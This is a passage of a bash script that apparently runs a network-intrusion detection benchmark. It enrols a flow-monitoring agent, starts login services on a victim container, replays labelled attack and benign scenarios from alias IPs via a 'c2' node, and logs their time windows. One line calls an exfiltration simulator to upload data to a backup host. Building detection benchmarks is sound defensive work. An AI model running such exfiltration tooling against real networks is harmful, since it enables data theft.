cfg['flush_interval_s'] = 2
# E2 experiment: nfstream timeouts set on the host (expanded before running in the victim).
if '${LAB_IDLE_TIMEOUT:-}': cfg['idle_timeout_s'] = int('${LAB_IDLE_TIMEOUT:-0}')
if '${LAB_ACTIVE_TIMEOUT:-}': cfg['active_timeout_s'] = int('${LAB_ACTIVE_TIMEOUT:-0}')
json.dump(cfg, open(p, 'w'), indent=2)
os.replace(p, '/etc/cybertron/agent.json')
PY"
  AGENT_ID="$(json_get 'd["agent_id"]' <"$LAB_STATE_DIR/etc/agent.json")"
  printf 'BENCH_AGENT_ID=%s\n' "$AGENT_ID" >>"$CRED_FILE"
  log "agent $AGENT_ID enrolled"

  log "warming up: waiting for the agent to come online and ship its first flows"
  for _ in $(seq 1 60); do
    lab_exec client "curl -s -o /dev/null --max-time 3 http://$VICTIM_IP/ || true"
    online="$(api GET /agents | json_get "sum(1 for a in d if a['id']=='$AGENT_ID' and a['online'])")"
    flows="$(api GET "/flows?limit=1&agent_id=$AGENT_ID" | json_get 'len(d)')"
    [[ "$online" == "1" && "$flows" -ge 1 ]] && break
    sleep 5
  done
  [[ "$online" == "1" && "${flows:-0}" -ge 1 ]] || {
    "${LAB[@]}" logs --tail 40 victim >&2 || true
    die "agent did not come online / ship flows within 5 min"
  }
  # The household's backup client checks in with its provider (from the victim's own address, not a
  # scored alias), so the backup host is a *familiar* destination before benign_backup runs, as a
  # real daily backup target would be. The console only flags big uploads to new destinations.
  lab_exec victim "python3 /lab/exfil.py --host $BACKUP_IP --mode tcp --port 443 --total-mb 0.05 --chunk-kb 50" \
    >/dev/null 2>&1 || log "  (backup check-in failed; benign_backup will look like a first-ever backup)"
  log "agent online and shipping; quiet period ${GAP}s before the first scenario"
  sleep "$GAP"
}

# v2_services <name>: the victim's test_v2 login services (Telnet :23, IMAP :143, web admin :8081)
# run only while a test_v2/benign_v2 scenario runs, so dev/test scenarios see the old set of open ports.
v2_services() {
  case "$(scenario_set "$1")" in
    test_v2 | benign_v2)
      lab_exec victim "kill -0 \$(cat /run/v2svc.pid 2>/dev/null) 2>/dev/null || { setsid $V2_SERVICES \
        >>/var/log/login_services.log 2>&1 </dev/null & echo \$! >/run/v2svc.pid; sleep 1; }" ;;
    *) lab_exec victim "[[ -f /run/v2svc.pid ]] && kill \$(cat /run/v2svc.pid) 2>/dev/null; rm -f /run/v2svc.pid" || true ;;
  esac
}

# Traffic check (run_scenarios.sh --traffic-check): count, on the victim's lab NIC, the packets to or
# from the run's alias with lab/scripts/pktcount.py. It shows only that the scenario produced traffic
# the agent could capture; it never reads the console. One JSON line per run in $TRAFFIC_LOG.
traffic_check_start() { # <alias>
  lab_exec victim "$SRC_SETUP; rm -f /tmp/pktcount.json; setsid python3 /lab/pktcount.py --iface \$lif \
    --host $1 --out /tmp/pktcount.json >/dev/null 2>&1 </dev/null & sleep 1"
}
traffic_check_stop() { # <name> <alias> <start> <end>
  local summary
  lab_exec victim "pkill -TERM -f '[p]ktcount.py'; for _ in 1 2 3 4 5 6; do \
    [[ -s /tmp/pktcount.json ]] && break; sleep 0.5; done; cat /tmp/pktcount.json 2>/dev/null" >"$WORK/pc.json" || true
  summary="$(python3 -c 'import json,sys
d=json.load(open(sys.argv[1]))
d.update(scenario=sys.argv[2], alias=sys.argv[3], start_utc=sys.argv[4], end_utc=sys.argv[5])
print(json.dumps(d))' "$WORK/pc.json" "$1" "$2" "$3" "$4" 2>/dev/null)" || summary=""
  if [[ -n "$summary" ]]; then
    printf '%s\n' "$summary" >>"$TRAFFIC_LOG"
    log "  traffic check: $(python3 -c 'import json,sys; d=json.loads(sys.argv[1])
print("%(packets)s pkts, %(bytes)s B, %(peers)s peers, %(five_tuples)s 5-tuples, top %(top)s" % d)' "$summary")"
  else
    log "  traffic check: no capture summary"
  fi
}

# run_scenario <name> <repeat-octet> <attack_log> <progress-label>
# Runs one scenario from its own alias 10.77.<octet>.<100+index> and appends its window to the log.
run_scenario() {
  local name="$1" r="$2" attack_log="$3" label="$4" idx=0 i alias_ip start end seed
  for i in "${!ALL_SCENARIOS[@]}"; do [[ "${ALL_SCENARIOS[$i]}" == "$name" ]] && idx=$i; done
  alias_ip="10.77.$r.$(( 100 + idx ))"
  seed=$(( SEED * 10000 + r * 100 + idx ))   # reproducible jitter/payloads per scenario and repeat
  scenario_spec "$name" "$alias_ip" "$seed"
  log "$label $name ($S_LABEL, $(scenario_set "$name")) from $alias_ip via $S_SERVICE"
  v2_services "$name"
  set_source "$S_SERVICE" "$alias_ip" "${S_PEERS[@]}"
  [[ -n "$S_DROP" ]] && lab_exec c2 "$EXT_SETUP; ip addr add $S_DROP/32 dev \$eif 2>/dev/null || true"
  [[ "${TRAFFIC_CHECK:-0}" == 1 ]] && traffic_check_start "$alias_ip"
  start="$(now_utc)"
  if ! lab_exec "$S_SERVICE" "timeout $S_TIMEOUT bash -c $(printf '%q' "$S_CMD")" >"$WORK/scn.out" 2>&1; then
    log "  (command exited non-zero; continuing)"
  fi
  end="$(now_utc)"
  sed 's/^/    | /' "$WORK/scn.out" | tail -n 4 >&2
  [[ "${TRAFFIC_CHECK:-0}" == 1 ]] && traffic_check_stop "$name" "$alias_ip" "$start" "$end"
  clear_source "$S_SERVICE" "$alias_ip" "${S_PEERS[@]}"
  [[ -n "$S_DROP" ]] && { lab_exec c2 "$EXT_SETUP; ip addr del $S_DROP/32 dev \$eif 2>/dev/null || true" || true; }
  printf '%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s\n' "$name" "$S_LABEL" "$start" "$end" "$S_ATTACKER" "$S_TARGET" \
    "$(csv_quote "$S_SERVICE: $S_CMD")" "$(scenario_set "$name")" "$alias_ip" "${S_PEERS[*]}" "$seed" >>"$attack_log"
}

# resolve_source auto|api|db -> prints api or db (db for a localhost console with deploy/ running)
resolve_source() {
  local src="$1"
  if [[ "$src" == "auto" ]]; then
    src=api
    if [[ "$CONSOLE" =~ ://(localhost|127\.0\.0\.1)([:/]|$) ]] &&
      [[ -n "$(docker compose -f "$REPO_ROOT/deploy/docker-compose.yml" ps -q postgres 2>/dev/null)" ]]; then
      src=db
    fi
  fi
  printf '%s' "$src"
}

# py_charts <script> [args...]: run a Python script with matplotlib if we can get it
# (host matplotlib, else `uv run --with matplotlib`), else plain python3 (charts skipped).
py_charts() {
  if python3 -c 'import matplotlib' 2>/dev/null; then
    python3 "$@"
  elif command -v uv >/dev/null 2>&1; then
    uv run -q --no-project --python 3.12 --with matplotlib==3.11.2 python "$@" || python3 "$@"
  else
    python3 "$@"
  fi
}
